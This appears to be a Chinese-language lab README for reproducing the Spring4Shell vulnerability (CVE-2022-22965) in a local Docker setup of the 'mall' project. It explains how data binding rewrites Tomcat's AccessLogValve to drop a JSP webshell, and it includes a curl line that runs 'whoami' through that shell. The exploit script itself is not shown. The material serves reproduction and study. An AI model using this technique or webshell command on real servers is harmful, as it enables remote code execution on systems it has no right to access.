# Spring4Shell (CVE-2022-22965) 复现

## 漏洞原理（基于代码分析）

1. **绑定路径**：`class.module.classLoader.resources.context.parent.pipeline.first.*`
   - `class`：Object.getClass()（POJO 的 class）
   - `module`：Class.getModule()（JDK 9+）
   - `classLoader`：WebappClassLoader（Tomcat WAR 部署）
   - `resources`：WebappClassLoaderBase.resources（StandardRoot）
   - `context`：StandardContext
   - `parent.pipeline.first`：Host 的 AccessLogValve

2. **利用流程**：通过 Spring MVC 的 `@ModelAttribute` 数据绑定，将恶意参数写入 AccessLogValve 的 pattern/suffix/directory，使 Tomcat 在记录访问日志时写入 JSP webshell 到 `webapps/ROOT/`，从而 RCE。

3. **条件**：Spring Framework 5.2.0–5.2.19 或 5.3.0–5.3.17、JDK 9+、Tomcat WAR 部署、带 `@ModelAttribute` 的 form 接口。

## 一键复现（使用 mall 本身）

```bash
cd /scr/hongwei/projects/adk-python/mall

# 1. 检出受影响版本
git checkout b925885~1

# 2. 打补丁（WAR 部署 + /greeting 接口）
./spring4shell_mall_reproduce/apply_patch.sh

# 3. 构建 WAR（需 JDK 11）
JAVA_HOME=/usr/lib/jvm/java-11-openjdk-amd64 mvn clean package -pl mall-admin -am -DskipTests

# 4. 启动并运行 POC
./spring4shell_mall_reproduce/run.sh
```

## 手动步骤

1. 执行上述 1–3 步
2. `cd spring4shell_mall_reproduce && docker-compose up -d mysql redis`
3. 等待 20 秒后导入：`docker exec -i spring4shell-mysql mysql -uroot -proot mall < ../document/sql/mall.sql`
4. `docker-compose up -d tomcat`，等待约 90 秒
5. `python3 poc.py --url http://localhost:9090/mall-admin/greeting`
6. 验证：`curl "http://localhost:9090/tomcatwar.jsp?pwd=j&cmd=whoami"`

## 清理

```bash
docker-compose down
```
